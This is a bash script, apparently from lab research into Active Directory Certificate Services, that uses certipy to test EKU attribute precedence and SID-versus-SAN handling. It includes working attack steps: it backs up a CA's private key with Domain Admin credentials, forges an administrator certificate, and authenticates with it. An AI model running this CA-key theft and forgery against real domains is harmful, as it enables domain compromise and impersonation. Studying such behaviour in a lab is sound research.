#!/usr/bin/env bash
# W3 open-question script: Q1 (SID extension vs SAN precedence), Q2 (EKU
# attribute precedence), and the CA-side half of Q5 (certutil -SetCATemplates
# +Name syntax).
set -u
DC=10.0.0.10
CA=10.0.0.11
CANAME=LAB-CA01-CA
UP='alice@lab.local'
PW='P@ssw0rd-alice'
DSID='S-1-5-21-1111111111-2222222222-3333333333'
WORK="$HOME/w3/openq"
rm -rf "$WORK"; mkdir -p "$WORK"; cd "$WORK" || exit 1

run() {
  echo "==================================================================="
  echo "\$ $*"
  echo "-------------------------------------------------------------------"
  "$@" 2>&1
  echo "[exit=$?]"
  echo
}
eku() {
  certipy cert -pfx "$1" -nokey -out "${1%.pfx}.crt" >/dev/null 2>&1
  echo "\$ openssl x509 -in ${1%.pfx}.crt -noout -text | sed -n '/X509v3 Extended Key Usage/,+3p;/X509v3 Subject Alternative Name/,+3p;/1.3.6.1.4.1.311.25.2/,+4p'"
  openssl x509 -in "${1%.pfx}.crt" -noout -text | sed -n \
    -e '/X509v3 Extended Key Usage/,+3p' \
    -e '/X509v3 Subject Alternative Name/,+3p' \
    -e '/1.3.6.1.4.1.311.25.2/,+4p'
  echo
}

echo "### open questions, $(date -u '+%Y-%m-%dT%H:%M:%SZ') UTC"
echo

echo "########## Q2. pKIExtendedKeyUsage vs msPKI-Certificate-Application-Policy ##########"
echo "--- Q2a. pKIEKU=ServerAuth, AppPolicy=ClientAuth ---"
run certipy req -u "$UP" -p "$PW" -dc-ip "$DC" -ns "$DC" -target "$CA" \
    -ca "$CANAME" -template W3-EKUConflict-A -out q2a
[ -f q2a.pfx ] && eku q2a.pfx
echo "--- Q2b. pKIEKU=ClientAuth, AppPolicy=ServerAuth ---"
run certipy req -u "$UP" -p "$PW" -dc-ip "$DC" -ns "$DC" -target "$CA" \
    -ca "$CANAME" -template W3-EKUConflict-B -out q2b
[ -f q2b.pfx ] && eku q2b.pfx

echo "########## Q1. forge a certificate with SAN UPN administrator and SID extension alice ##########"
echo "(needs the CA key: certipy ca -backup as a Domain Admin + CA local admin)"
run certipy ca -backup -ca "$CANAME" -u 'Administrator@lab.local' -p 'P@ssw0rd' \
    -dc-ip "$DC" -ns "$DC" -target "$CA"
[ -f "$CANAME.pfx" ] && run certipy cert -pfx "$CANAME.pfx" -nokey -out ca.crt
[ -f ca.crt ] && { echo '$ openssl x509 -in ca.crt -noout -subject -issuer'; openssl x509 -in ca.crt -noout -subject -issuer; echo; }

if [ -f "$CANAME.pfx" ]; then
  run certipy forge -ca-pfx "$CANAME.pfx" -upn 'administrator@lab.local' -sid "$DSID-1103" -out q1-forged
  eku q1-forged.pfx
  run certipy auth -pfx q1-forged.pfx -dc-ip "$DC" -ns "$DC"
fi

echo "########## Q5b. certutil -SetCATemplates +Name on the CA ##########"
echo "(the template is unlinked first, then re-linked with the + syntax, then requested)"
echo "-unlink is done from the DC in W3-11; here the + form is exercised on the CA"
